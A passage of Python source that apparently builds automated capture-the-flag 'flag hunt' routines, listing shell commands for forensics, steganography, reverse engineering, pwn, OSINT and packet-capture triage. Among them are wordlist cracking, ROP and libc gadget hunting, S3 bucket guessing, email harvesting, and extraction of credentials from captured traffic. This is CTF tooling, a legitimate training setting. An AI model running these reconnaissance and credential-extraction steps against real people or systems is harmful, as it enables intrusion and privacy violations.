    b.add("Document Sweep", "mkdir -p \"$ART/doc\"; pdftotext \"$PTH\" \"$ART/doc/t.txt\" >> \"$LOG\" 2>&1; cat \"$ART/doc/t.txt\" >> \"$LOG\" 2>&1; unzip -o \"$PTH\" -d \"$ART/doc/x\" >> \"$LOG\" 2>&1", ("file",), locations=["pdf text", "office xml"], produces=("extracted",))
    b.add("Hex Sweep", "xxd \"$PTH\" | head -n 100 >> \"$LOG\" 2>&1; xxd \"$PTH\" | tail -n 200 >> \"$LOG\" 2>&1", ("file",), locations=["head", "tail"])
    b.add("Carve Sweep", "mkdir -p \"$ART/cv\"; have foremost && timeout 300 foremost -i \"$PTH\" -o \"$ART/cv\" >> \"$LOG\" 2>&1", ("file",), timeout=600, requires=(("foremost",),), locations=["carved files"], produces=("carved",))
    b.add("Memory Strings", "have volatility3 && timeout 300 volatility3 -f \"$PTH\" windows.info >> \"$LOG\" 2>&1; strings -n 6 \"$PTH\" | grep -Ei \"$FMT\" >> \"$LOG\" 2>&1", ("file",), timeout=420, locations=["volatility info", "memory strings"])
    b.add("Git Artifacts", "[ -d \"$PTH/.git\" ] && cd \"$PTH\" && git log --all --oneline >> \"$LOG\" 2>&1 && git grep -i flag $(git rev-list --all 2>/dev/null) >> \"$LOG\" 2>&1; [ -f \"$PTH\" ] && strings \"$PTH\" | grep -i flag >> \"$LOG\" 2>&1", ("repo", "file"), locations=["git log", "git grep"])
    b.add("Disk Strings", "have mmls && mmls \"$PTH\" >> \"$LOG\" 2>&1; have fls && fls -r \"$PTH\" >> \"$LOG\" 2>&1; strings -n 6 \"$PTH\" | grep -Ei \"$FMT\" | head -n 300 >> \"$LOG\" 2>&1", ("file", "binary"), timeout=420, requires=(("fls", "strings"),), locations=["partitions", "raw strings"])
    b.add("Hive Sweep", "have reglookup && reglookup \"$PTH\" >> \"$LOG\" 2>&1; strings -n 6 \"$PTH\" | grep -Ei 'flag|password' >> \"$LOG\" 2>&1", ("file",), timeout=300, locations=["registry keys"])
    b.add("Sqlite Sweep", "sqlite3 \"$PTH\" '.tables' >> \"$LOG\" 2>&1; sqlite3 \"$PTH\" '.dump' | head -n 500 >> \"$LOG\" 2>&1", ("file",), requires=(("sqlite3",),), locations=["tables", "dump"])
    b.add("Mail Sweep", "cat \"$PTH\" >> \"$LOG\" 2>&1; mkdir -p \"$ART/mail\"; have munpack && munpack -C \"$ART/mail\" -t \"$PTH\" >> \"$LOG\" 2>&1", ("file",), locations=["headers", "mime parts"], produces=("extracted",))
    b.add("Log Sweep", "grep -Eai 'flag|pass|user|error|POST|200' \"$PTH\" | head -n 400 >> \"$LOG\" 2>&1", ("text", "file"), locations=["log lines"])
    b.add("Timeline Build", "have fls && fls -r -m / \"$PTH\" | head -n 400 >> \"$LOG\" 2>&1", ("file",), locations=["bodyfile"])
    b.add("Browser Artifacts", "find \"$PTH\" -iname '*history*' -o -iname '*.sqlite' -o -iname 'Cookies' 2>/dev/null | while read -r f; do sqlite3 \"$f\" '.dump' | head -n 200 >> \"$LOG\" 2>&1; done", ("file", "dir"), timeout=300, locations=["history", "cookies"])
    b.add("Bulk Extract", "mkdir -p \"$ART/bk\"; have bulk_extractor && timeout 420 bulk_extractor -o \"$ART/bk\" \"$PTH\" >> \"$LOG\" 2>&1", ("file",), timeout=600, requires=(("bulk_extractor",),), locations=["bulk features"], produces=("extracted",))
    b.add("Pcap Inside", "file \"$PTH\" | grep -qi pcap && tshark -r \"$PTH\" -T fields -e data.data >> \"$LOG\" 2>&1; strings \"$PTH\" >> \"$LOG\" 2>&1", ("file", "pcap"), locations=["pcap data"])
    b.add("Hash Verify", "md5sum \"$PTH\" >> \"$LOG\" 2>&1; sha1sum \"$PTH\" >> \"$LOG\" 2>&1; sha256sum \"$PTH\" >> \"$LOG\" 2>&1", ("file", "binary"), locations=["hashes"])
    return b.cap("FORENSICS FLAG HUNT", "Inspect files dumps hives logs sqlite mail timelines and embedded data", ("file", "text", "dir", "archive", "pcap", "binary"), ["strings", "exif", "binwalk offsets", "archive entries", "carved output", "sqlite tables"])


def build_stego():
    b = Builder("ctf.stego-flag-hunt", "stego")
    b.add("Image Metadata", "have exiftool && exiftool -a -G1 \"$PTH\" >> \"$LOG\" 2>&1; have identify && identify -verbose \"$PTH\" >> \"$LOG\" 2>&1", ("image",), locations=["exif", "props"])
    b.add("Lsb Extract", "python3 -c 'import sys\ntry: from PIL import Image\nexcept Exception as e: print(\"no pillow\",e); raise SystemExit\nimg=Image.open(sys.argv[1]).convert(\"RGB\");px=list(img.getdata())[:500000]\nfor p in (0,1,2):\n for o in (0,1):\n  s=\"\".join(str(c[p]&1) for c in px)\n  if o: s=s[::-1]\n  b=bytearray()\n  for i in range(0,len(s)-7,8): b.append(int(s[i:i+8],2))\n  t=b.decode(\"latin1\",\"ignore\")\n  if \"flag\" in t.lower() or \"{\" in t: print(p,o,t[:2500])' \"$PTH\" >> \"$LOG\" 2>&1", ("image",), timeout=300, requires=(("python3",),), locations=["rgb lsb planes"])
    b.add("Zsteg Scan", "have zsteg && zsteg -a \"$PTH\" >> \"$LOG\" 2>&1", ("image",), timeout=300, requires=(("zsteg",),), locations=["all channels"])
    b.add("Steghide Extract", "for p in \"${PASSWORD:-}\" ''; do steghide info \"$PTH\" -p \"$p\" >> \"$LOG\" 2>&1; steghide extract -sf \"$PTH\" -p \"$p\" -xf \"$ART/st.txt\" -f >> \"$LOG\" 2>&1; [ -f \"$ART/st.txt\" ] && cat \"$ART/st.txt\" >> \"$LOG\" 2>&1 && break; done", ("image", "audio"), timeout=240, requires=(("steghide",),), locations=["given pass", "empty pass"])
    b.add("Stegseek Crack", "have stegseek && timeout 420 stegseek \"$PTH\" \"${WORDLIST:-/usr/share/wordlists/rockyou.txt}\" -xf \"$ART/sk.txt\" >> \"$LOG\" 2>&1; [ -f \"$ART/sk.txt\" ] && cat \"$ART/sk.txt\" >> \"$LOG\" 2>&1", ("image",), timeout=480, requires=(("stegseek",),), locations=["wordlist"])
    b.add("Png Chunks", "python3 -c 'import struct,sys\nb=open(sys.argv[1],\"rb\").read();i=8\nwhile i<len(b)-8:\n l=struct.unpack(\">I\",b[i:i+4])[0];t=b[i+4:i+8].decode(\"latin1\")\n print(t,l)\n if t in (\"tEXt\",\"zTXt\",\"iTXt\"): print(b[i+8:i+8+l][:300])\n i+=12+l' \"$PTH\" >> \"$LOG\" 2>&1", ("image",), locations=["chunks"])
    b.add("Jpeg Appn", "python3 -c 'import sys\nb=open(sys.argv[1],\"rb\").read();i=2\nwhile i<len(b)-4 and b[i]==0xFF:\n m=b[i+1];l=int.from_bytes(b[i+2:i+4],\"big\")\n if 0xE0<=m<=0xEF: print(hex(m),b[i+4:i+4+l][:200])\n i+=2+l' \"$PTH\" >> \"$LOG\" 2>&1", ("image",), locations=["appn"])
    b.add("Gif Frames", "mkdir -p \"$ART/gf\"; have convert && convert \"$PTH\" -coalesce \"$ART/gf/f_%03d.png\" >> \"$LOG\" 2>&1; strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1", ("image",), timeout=300, requires=(("convert",),), locations=["frames"], produces=("frames",))
    b.add("Bmp Palette", "file \"$PTH\" >> \"$LOG\" 2>&1; xxd \"$PTH\" | head -n 80 >> \"$LOG\" 2>&1", ("image",), locations=["header", "palette"])
    b.add("Qr Decode", "have zbarimg && zbarimg --raw \"$PTH\" >> \"$LOG\" 2>&1; for s in 200 400; do have convert && convert \"$PTH\" -resize ${s}% \"$ART/q$s.png\" 2>/dev/null && zbarimg --raw \"$ART/q$s.png\" >> \"$LOG\" 2>&1; done", ("image",), timeout=300, requires=(("zbarimg",),), locations=["qr", "scaled"])
    b.add("Audio Spectro", "have sox && sox \"$PTH\" -n spectrogram -o \"$ART/sp.png\" >> \"$LOG\" 2>&1; have exiftool && exiftool \"$PTH\" >> \"$LOG\" 2>&1", ("audio",), timeout=300, locations=["spectrogram"], produces=("spectrogram",))
    b.add("Audio Lsb", "python3 -c 'import wave,sys\ntry: w=wave.open(sys.argv[1],\"rb\")\nexcept Exception as e: print(\"not wav\",e); raise SystemExit\nd=w.readframes(min(w.getnframes(),600000))\ns=\"\".join(str(b&1) for b in d[:300000]);o=bytearray()\nfor i in range(0,len(s)-7,8): o.append(int(s[i:i+8],2))\nprint(o.decode(\"latin1\",\"ignore\")[:2000])' \"$PTH\" >> \"$LOG\" 2>&1", ("audio",), timeout=300, locations=["wav lsb"])
    b.add("Whitespace Stego", "python3 -c 'import sys\nb=open(sys.argv[1],\"rb\").read()[:300000]\nfor pair in ((9,32),(32,9)):\n s=\"\".join(\"1\" if c==pair[0] else \"0\" if c==pair[1] else \"\" for c in b)\n o=bytearray()\n for i in range(0,len(s)-7,8): o.append(int(s[i:i+8],2))\n print(pair,o.decode(\"latin1\",\"ignore\")[:1200])' \"$PTH\" >> \"$LOG\" 2>&1", ("text", "file"), timeout=240, locations=["tab space bits"])
    b.add("Zero Width", "python3 -c 'import sys\ns=open(sys.argv[1],\"rb\").read().decode(\"utf-8\",\"ignore\")\nprint(\"zwsp\",s.count(\"\\u200b\"),\"zwnj\",s.count(\"\\u200c\"))\ns=\"\".join(\"0\" if c==\"\\u200b\" else \"1\" if c==\"\\u200c\" else \"\" for c in s)\no=bytearray()\nfor i in range(0,len(s)-7,8): o.append(int(s[i:i+8],2))\nprint(o.decode(\"latin1\",\"ignore\")[:1200])' \"$PTH\" >> \"$LOG\" 2>&1", ("text", "file"), timeout=240, locations=["zero width"])
    b.add("Exif Gps", "have exiftool && exiftool -gps:all -a \"$PTH\" >> \"$LOG\" 2>&1; have exiftool && exiftool -b -ThumbnailImage \"$PTH\" > \"$ART/thumb.jpg\" 2>/dev/null", ("image",), locations=["gps", "thumbnail"])
    b.add("Hidden Bytes", "python3 -c 'import sys\nb=open(sys.argv[1],\"rb\").read()\nprint(len(b),b[-400:])' \"$PTH\" >> \"$LOG\" 2>&1", ("file",), locations=["tail"])
    b.add("Appended Data", "for m in IEND ffd9 PK 7zXZ; do off=$(grep -abo \"$m\" \"$PTH\" | tail -n 1 | cut -d: -f1); [ -n \"$off\" ] && tail -c +$((off+1)) \"$PTH\" | head -c 6000 >> \"$LOG\" 2>&1; done", ("image", "file"), locations=["post IEND", "post EOI"])
    b.add("Polyglot Check", "file \"$PTH\" >> \"$LOG\" 2>&1; have binwalk && binwalk \"$PTH\" >> \"$LOG\" 2>&1", ("image", "file"), locations=["signatures"])
    b.add("Outguess Extract", "have outguess && outguess -r \"$PTH\" \"$ART/og.txt\" >> \"$LOG\" 2>&1; [ -f \"$ART/og.txt\" ] && cat \"$ART/og.txt\" >> \"$LOG\" 2>&1", ("image",), requires=(("outguess",),), locations=["outguess"])
    b.add("F5 Extract", "have f5 && f5 -e -p '' \"$PTH\" \"$ART/f5.txt\" >> \"$LOG\" 2>&1; [ -f \"$ART/f5.txt\" ] && cat \"$ART/f5.txt\" >> \"$LOG\" 2>&1", ("image",), requires=(("f5",),), locations=["f5"])
    b.add("Video Frames", "mkdir -p \"$ART/vf\"; have ffmpeg && timeout 300 ffmpeg -y -i \"$PTH\" -vf fps=2 \"$ART/vf/f_%04d.png\" >> \"$LOG\" 2>&1; for f in \"$ART/vf\"/*.png; do [ -f \"$f\" ] && zbarimg --raw \"$f\" >> \"$LOG\" 2>&1; done", ("video",), timeout=480, requires=(("ffmpeg",),), locations=["frames", "frame qr"], produces=("frames",))
    b.add("Ocr Sweep", "have tesseract && tesseract \"$PTH\" stdout >> \"$LOG\" 2>&1", ("image",), timeout=300, requires=(("tesseract",),), locations=["ocr"])
    return b.cap("STEGO FLAG HUNT", "Extract hidden data from image audio video and text carriers", ("image", "audio", "video", "text", "file"), ["exif", "lsb", "zsteg", "steghide", "chunks", "spectrogram", "appended bytes", "qr"])


def build_reverse():
    b = Builder("ctf.reverse-flag-hunt", "reverse")
    b.add("Strings Search", "strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; strings -el \"$PTH\" >> \"$LOG\" 2>&1", ("binary", "apk", "file"), locations=["rodata strings"])
    b.add("Symbol Search", "have nm && nm -an \"$PTH\" >> \"$LOG\" 2>&1; have readelf && readelf -Ws \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), requires=(("nm", "readelf", "objdump"),), locations=["symbols"])
    b.add("Disasm Search", "have objdump && objdump -d -M intel \"$PTH\" | grep -B3 -A30 -i 'flag\\|strcmp\\|memcmp' | head -n 400 >> \"$LOG\" 2>&1", ("binary",), timeout=420, requires=(("objdump", "r2"),), locations=["strcmp callsites"])
    b.add("Runtime Trace", "chmod +x \"$PTH\" 2>/dev/null; have ltrace && timeout 60 ltrace -s 200 \"$PTH\" >> \"$LOG\" 2>&1; have strace && timeout 60 strace -s 200 -f \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), timeout=240, requires=(("ltrace", "strace"),), locations=["ltrace", "strace"])
    b.add("Radare Search", "have r2 && r2 -A -qc 'izz~flag; iz~flag; axt @@ str.*flag*' \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), timeout=420, requires=(("r2",),), locations=["r2 strings", "xrefs"])
    b.add("Ghidra Export", "mkdir -p \"$ART/gh\"; have analyzeHeadless && timeout 420 analyzeHeadless \"$ART/gh\" p -import \"$PTH\" -postScript PrintStringTable.java >> \"$LOG\" 2>&1; strings -n 4 \"$PTH\" | grep -Ei \"$FMT\" >> \"$LOG\" 2>&1", ("binary",), timeout=480, requires=(("analyzeHeadless",),), locations=["ghidra strings"])
    b.add("Python Bytecode", "have uncompyle6 && uncompyle6 \"$PTH\" >> \"$LOG\" 2>&1; have pycdc && pycdc \"$PTH\" >> \"$LOG\" 2>&1; strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1", ("file",), timeout=300, locations=["decompile"])
    b.add("Java Decompile", "mkdir -p \"$ART/jv\"; unzip -o \"$PTH\" -d \"$ART/jv\" >> \"$LOG\" 2>&1; have jadx && timeout 420 jadx -d \"$ART/jv/j\" \"$PTH\" >> \"$LOG\" 2>&1", ("archive", "apk"), timeout=480, requires=(("jadx",),), locations=["classes"], produces=("sources",))
    b.add("Dotnet Decompile", "strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; have monodis && monodis \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), timeout=300, locations=["ildasm"])
    b.add("Packed Binary", "have upx && upx -d \"$PTH\" -o \"$ART/upx\" >> \"$LOG\" 2>&1; [ -f \"$ART/upx\" ] && strings -n 4 \"$ART/upx\" >> \"$LOG\" 2>&1", ("binary",), timeout=300, requires=(("upx",),), locations=["unpacked"])
    b.add("Go Binary", "have go && go version -m \"$PTH\" >> \"$LOG\" 2>&1; strings -n 6 \"$PTH\" | grep -Ei 'flag|main\\.' | head -n 300 >> \"$LOG\" 2>&1", ("binary",), locations=["go symbols"])
    b.add("Rust Binary", "strings -n 6 \"$PTH\" | grep -Ei 'flag|panic' | head -n 300 >> \"$LOG\" 2>&1", ("binary",), locations=["rust strings"])
    b.add("Wasm Inspect", "strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; have wasm2wat && wasm2wat \"$PTH\" >> \"$LOG\" 2>&1", ("file",), timeout=300, locations=["wasm"])
    b.add("Elf Sections", "have readelf && readelf -S \"$PTH\" >> \"$LOG\" 2>&1; have objdump && objdump -s -j .rodata \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), locations=["sections", "rodata"])
    b.add("Env Checks", "strings -n 4 \"$PTH\" | grep -Ei 'getenv|environ|argv' >> \"$LOG\" 2>&1", ("binary",), locations=["getenv"])
    b.add("Anti Debug", "strings -n 4 \"$PTH\" | grep -Ei 'ptrace|debug|gdb' >> \"$LOG\" 2>&1", ("binary",), locations=["ptrace"])
    b.add("Packer Detect", "have diec && diec \"$PTH\" >> \"$LOG\" 2>&1; file \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), locations=["packer"])
    b.add("Base64 Blobs", "grep -aoE '[A-Za-z0-9+/=]{24,}' \"$PTH\" | head -n 40 | while read -r x; do printf '%s' \"$x\" | base64 -d 2>/dev/null | head -c 300 >> \"$LOG\"; echo >> \"$LOG\"; done", ("binary", "file"), locations=["base64 runs"])
    b.add("Compare Chain", "have objdump && objdump -d -M intel \"$PTH\" | grep -A6 -B2 'cmp.*0x' | head -n 400 >> \"$LOG\" 2>&1; have readelf && readelf -x .rodata \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), locations=["cmp immediates"])
    b.add("License Clues", "strings -n 4 \"$PTH\" | grep -Ei 'serial|license|key|activate|trial' >> \"$LOG\" 2>&1", ("binary",), locations=["license strings"])
    b.add("Resource Blobs", "strings -n 8 \"$PTH\" | head -n 500 >> \"$LOG\" 2>&1", ("binary", "file"), locations=["resources"])
    return b.cap("REVERSE FLAG HUNT", "Triage binaries bytecode and scripts for hardcoded flags and comparison paths", ("binary", "apk", "ipa", "file", "text"), ["strings", "symbols", "strcmp callsites", "r2 xrefs", "rodata dump", "cmp immediates"])


def build_pwn():
    b = Builder("ctf.pwn-flag-hunt", "pwn")
    b.add("Local Flag", "for f in flag flag.txt /flag /flag.txt /home/*/flag* ./flag*; do [ -e \"$f\" ] && cat \"$f\" >> \"$LOG\" 2>&1; done", ("binary", "dir"), locations=["cwd flag", "/flag"])
    b.add("Binary Context", "file \"$PTH\" >> \"$LOG\" 2>&1; have checksec && checksec --file=\"$PTH\" >> \"$LOG\" 2>&1; ldd \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), locations=["file type", "checksec"])
    b.add("Strings Sweep", "strings -n 4 \"$PTH\" >> \"$LOG\" 2>&1; strings -n 4 \"$PTH\" | grep -E '/bin/sh|system|cat' >> \"$LOG\" 2>&1", ("binary",), locations=["strings", "shell refs"])
    b.add("Rop Gadgets", "have ROPgadget && timeout 300 ROPgadget --binary \"$PTH\" | head -n 400 >> \"$LOG\" 2>&1", ("binary",), timeout=420, requires=(("ROPgadget", "ropper"),), locations=["gadgets"])
    b.add("One Gadget", "L=$(ldd \"$PTH\" 2>/dev/null | awk '/libc\\.so/{print $3; exit}'); have one_gadget && [ -n \"$L\" ] && one_gadget \"$L\" >> \"$LOG\" 2>&1", ("binary",), timeout=300, requires=(("one_gadget",),), locations=["one_gadget"])
    b.add("Format String", "strings -n 4 \"$PTH\" | grep -E '%p|%n|%s' >> \"$LOG\" 2>&1", ("binary",), locations=["format strings"])
    b.add("Stack Clues", "have objdump && objdump -d -M intel \"$PTH\" | grep -B4 -A20 'gets@plt\\|read@plt' | head -n 300 >> \"$LOG\" 2>&1", ("binary",), locations=["gets calls"])
    b.add("Heap Clues", "strings -n 4 \"$PTH\" | grep -E 'malloc|free|__free_hook|tcache' >> \"$LOG\" 2>&1", ("binary",), locations=["malloc refs"])
    b.add("Libc Identify", "L=$(ldd \"$PTH\" 2>/dev/null | awk '/libc\\.so/{print $3; exit}'); [ -n \"$L\" ] && strings \"$L\" | grep -E 'GNU C Library|release version' >> \"$LOG\" 2>&1; have readelf && readelf -n \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), locations=["libc version"])
    b.add("Syscall Trace", "chmod +x \"$PTH\" 2>/dev/null; have strace && timeout 90 strace -s 200 -f \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), timeout=240, requires=(("strace",),), locations=["syscalls"])
    b.add("Shell Strings", "strings -n 4 \"$PTH\" | grep -E '/bin/sh|sh -c|cat flag' >> \"$LOG\" 2>&1", ("binary",), locations=["shell strings"])
    b.add("Elf Sections", "have readelf && readelf -S \"$PTH\" >> \"$LOG\" 2>&1; have objdump && objdump -s -j .rodata \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), locations=["sections"])
    b.add("Got Plt", "have objdump && objdump -R \"$PTH\" >> \"$LOG\" 2>&1; have readelf && readelf -r \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), locations=["relocations"])
    b.add("Canary Check", "have checksec && checksec --file=\"$PTH\" >> \"$LOG\" 2>&1; have objdump && objdump -d -M intel \"$PTH\" | grep -c 'fs:0x28' >> \"$LOG\" 2>&1", ("binary",), locations=["canary"])
    b.add("Pie Nx Check", "have readelf && readelf -h \"$PTH\" >> \"$LOG\" 2>&1; have readelf && readelf -l \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), locations=["elf type", "GNU_STACK"])
    b.add("Seccomp Check", "strings -n 4 \"$PTH\" | grep -Ei 'seccomp|prctl|sandbox' >> \"$LOG\" 2>&1", ("binary",), locations=["seccomp"])
    b.add("Gdb Batch", "have gdb && timeout 120 gdb -batch -ex \"file $PTH\" -ex 'info functions' >> \"$LOG\" 2>&1", ("binary",), timeout=240, requires=(("gdb",),), locations=["gdb symbols"])
    b.add("Pwntools Probe", "python3 -c 'import sys\ntry:\n from pwn import ELF\n e=ELF(sys.argv[1],checksec=False); print(e.checksec()); print([s for s in e.symbols if \"flag\" in s.lower()])\nexcept Exception as x: print(x)' \"$PTH\" >> \"$LOG\" 2>&1", ("binary",), requires=(("python3",),), locations=["elf symbols"])
    b.add("Ret2libc Hints", "L=$(ldd \"$PTH\" 2>/dev/null | awk '/libc\\.so/{print $3; exit}'); [ -n \"$L\" ] && { strings \"$L\" | grep -E '^/bin/sh' >> \"$LOG\" 2>&1; nm -D \"$L\" 2>/dev/null | grep -E ' system' >> \"$LOG\" 2>&1; }", ("binary",), locations=["libc binsh"])
    b.add("Docker Run", "have docker && timeout 180 docker run --rm -v \"$PTH\":/t:ro ubuntu:22.04 sh -c 'strings /t | grep -i flag' >> \"$LOG\" 2>&1", ("binary",), timeout=300, requires=(("docker",),), locations=["container strings"])
    return b.cap("PWN FLAG HUNT", "Exploit context, mitigations, leak and write paths for binary challenges", ("binary", "file", "dir", "tcp"), ["local flag", "checksec", "gadgets", "libc", "/bin/sh"])


def build_osint():
    b = Builder("ctf.osint-flag-hunt", "osint")
    b.add("Page Sweep", "$C \"$U\" >> \"$LOG\" 2>&1; $C \"$R/robots.txt\" >> \"$LOG\" 2>&1", ("web", "domain"), network=True, locations=["body", "robots"])
    b.add("Dns Records", "for r in TXT ANY MX NS; do dig +short \"$D\" $r >> \"$LOG\" 2>&1; done", ("domain", "web"), network=True, requires=(("dig",),), locations=["dns txt"])
    b.add("Whois Records", "have whois && whois \"$D\" >> \"$LOG\" 2>&1", ("domain",), network=True, requires=(("whois",),), locations=["whois"])
    b.add("Repo Commits", "have git && timeout 240 git clone --depth 50 \"$U\" \"$ART/repo\" >> \"$LOG\" 2>&1; [ -d \"$ART/repo/.git\" ] && cd \"$ART/repo\" && git log -p --all | grep -Ei flag >> \"$LOG\" 2>&1", ("repo", "web"), timeout=420, network=True, requires=(("git",),), locations=["git log -p"], produces=("repo",))
    b.add("Github Search", "$C \"https://api.github.com/search/code?q=${USERNAME:-}+flag\" >> \"$LOG\" 2>&1", ("domain", "web"), network=True, locations=["github search"])
    b.add("Wayback Pages", "$C \"https://web.archive.org/cdx/search/cdx?url=$U&output=text&fl=original&collapse=urlkey&limit=200\" >> \"$LOG\" 2>&1", ("web", "domain"), network=True, locations=["wayback"])
    b.add("Public Files", "for p in /flag.txt /flag /public/flag.txt /static/flag.txt; do $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), network=True, locations=["public files"])
    b.add("Source Maps", "for p in /main.js.map /app.js.map /bundle.js.map; do $C \"$R$p\" >> \"$LOG\" 2>&1; done", ("web",), network=True, locations=["sourcemaps"])
    b.add("Username Sweep", "for s in github.com gitlab.com keybase.io; do $C \"https://$s/${USERNAME:-}\" >> \"$LOG\" 2>&1; done", ("domain",), timeout=300, network=True, locations=["profiles"])
    b.add("Metadata Leak", "$C \"$U\" -o \"$ART/m.bin\" >> \"$LOG\" 2>&1; have exiftool && exiftool \"$ART/m.bin\" >> \"$LOG\" 2>&1", ("web",), network=True, locations=["metadata"])
    b.add("Cert Transparency", "$C \"https://crt.sh/?q=$D&output=json\" >> \"$LOG\" 2>&1", ("domain",), network=True, locations=["crt.sh"])
    b.add("Paste Search", "$C \"https://psbdmp.ws/api/search/$(echo $D | tr -dc a-zA-Z0-9)\" >> \"$LOG\" 2>&1", ("domain",), network=True, locations=["paste dumps"])
    b.add("Bucket Guess", "N=$(echo \"$D\" | cut -d. -f1); for x in \"$N\" \"$N-backup\" \"$N-dev\" \"$N-assets\"; do $C \"https://$x.s3.amazonaws.com/\" >> \"$LOG\" 2>&1; done", ("domain", "cloud"), network=True, locations=["s3 guesses"])
    b.add("Robots Archive", "$C \"https://web.archive.org/cdx/search/cdx?url=$U/robots.txt&output=text&fl=timestamp,original&limit=30\" >> \"$LOG\" 2>&1", ("web",), network=True, locations=["archived robots"])
    b.add("Tech Fingerprint", "$C -D - -o /dev/null \"$U\" >> \"$LOG\" 2>&1", ("web",), network=True, locations=["headers"])
    b.add("Favicon Hash", "$C \"$U/favicon.ico\" -o \"$ART/fav.ico\" >> \"$LOG\" 2>&1; [ -s \"$ART/fav.ico\" ] && python3 -c 'import base64,hashlib,sys\nprint(hashlib.md5(base64.encodebytes(open(sys.argv[1],\"rb\").read())).hexdigest())' \"$ART/fav.ico\" >> \"$LOG\" 2>&1", ("web",), network=True, locations=["favicon hash"])
    b.add("Email Harvest", "$C \"$U\" | grep -Eo '[A-Za-z0-9._%+-]+@[A-Za-z0-9.-]+' | sort -u >> \"$LOG\" 2>&1", ("web",), network=True, locations=["emails"])
    b.add("Sitemap Archive", "$C \"https://web.archive.org/cdx/search/cdx?url=$U*&output=text&fl=original&collapse=urlkey&limit=300\" >> \"$LOG\" 2>&1", ("web",), network=True, locations=["archived urls"])
    b.add("Dns Subdomains", "for s in www dev staging admin test flag api; do dig +short \"$s.$D\" >> \"$LOG\" 2>&1; done", ("domain",), network=True, requires=(("dig",),), locations=["subdomains"])
    b.add("Social Profile", "for s in \"https://twitter.com/${USERNAME:-}\" \"https://t.me/${USERNAME:-}\"; do $C \"$s\" >> \"$LOG\" 2>&1; done", ("domain",), network=True, locations=["social"])
    return b.cap("OSINT FLAG HUNT", "Harvest public artifacts: dns whois git history wayback certs buckets sourcemaps", ("web", "domain", "repo"), ["dns txt", "whois", "wayback", "crt.sh", "s3", "sourcemaps"], True)


def build_network():
    b = Builder("ctf.network-flag-hunt", "network")
    b.add("Pcap Strings", "strings -n 4 \"${PCAP:-$PTH}\" >> \"$LOG\" 2>&1", ("pcap", "file"), locations=["raw strings"])
    b.add("Http Streams", "tshark -r \"${PCAP:-$PTH}\" -Y http -T fields -e http.host -e http.request.uri -e http.file_data >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["http bodies"])
    b.add("Tcp Streams", "P=\"${PCAP:-$PTH}\"; N=$(tshark -r \"$P\" -T fields -e tcp.stream 2>/dev/null | sort -un | tail -1); for s in $(seq 0 $(( ${N:-10} > 40 ? 40 : ${N:-10} ))); do tshark -r \"$P\" -q -z follow,tcp,ascii,$s >> \"$LOG\" 2>&1; done", ("pcap",), timeout=600, requires=(("tshark",),), locations=["tcp streams"])
    b.add("Udp Streams", "P=\"${PCAP:-$PTH}\"; for s in 0 1 2 3 4; do tshark -r \"$P\" -q -z follow,udp,ascii,$s >> \"$LOG\" 2>&1; done", ("pcap",), timeout=420, requires=(("tshark",),), locations=["udp streams"])
    b.add("Dns Queries", "tshark -r \"${PCAP:-$PTH}\" -Y dns -T fields -e dns.qry.name -e dns.txt >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["dns txt"])
    b.add("Ftp Creds", "tshark -r \"${PCAP:-$PTH}\" -Y ftp -T fields -e ftp.request.command -e ftp.request.arg >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["ftp creds"])
    b.add("Mail Creds", "tshark -r \"${PCAP:-$PTH}\" -Y 'smtp || pop || imap' >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["mail auth"])
    b.add("Telnet Data", "tshark -r \"${PCAP:-$PTH}\" -Y telnet -T fields -e telnet.data >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["telnet"])
    b.add("Irc Chat", "tshark -r \"${PCAP:-$PTH}\" -Y 'tcp.port==6667' -T fields -e data.data >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["irc"])
    b.add("Export Objects", "mkdir -p \"$ART/obj\"; tshark -r \"${PCAP:-$PTH}\" --export-objects http,\"$ART/obj\" >> \"$LOG\" 2>&1", ("pcap",), timeout=480, requires=(("tshark",),), locations=["objects"], produces=("objects",))
    b.add("Usb Capture", "tshark -r \"${PCAP:-$PTH}\" -Y usb -T fields -e usb.capdata -e usbhid.data >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["usb hid"])
    b.add("Icmp Data", "tshark -r \"${PCAP:-$PTH}\" -Y icmp -T fields -e data.data >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["icmp data"])
    b.add("Wifi Handshake", "have aircrack-ng && aircrack-ng \"${PCAP:-$PTH}\" >> \"$LOG\" 2>&1; tshark -r \"${PCAP:-$PTH}\" -Y 'wlan.fc.type==0' -T fields -e wlan.ssid >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["ssid"])
    b.add("Protocol Stats", "tshark -r \"${PCAP:-$PTH}\" -q -z io,phs >> \"$LOG\" 2>&1; tshark -r \"${PCAP:-$PTH}\" -q -z conv,tcp >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["hierarchy", "conversations"])
    b.add("Dhcp Hosts", "tshark -r \"${PCAP:-$PTH}\" -Y dhcp -T fields -e dhcp.option.hostname >> \"$LOG\" 2>&1", ("pcap",), timeout=420, requires=(("tshark",),), locations=["hostnames"])
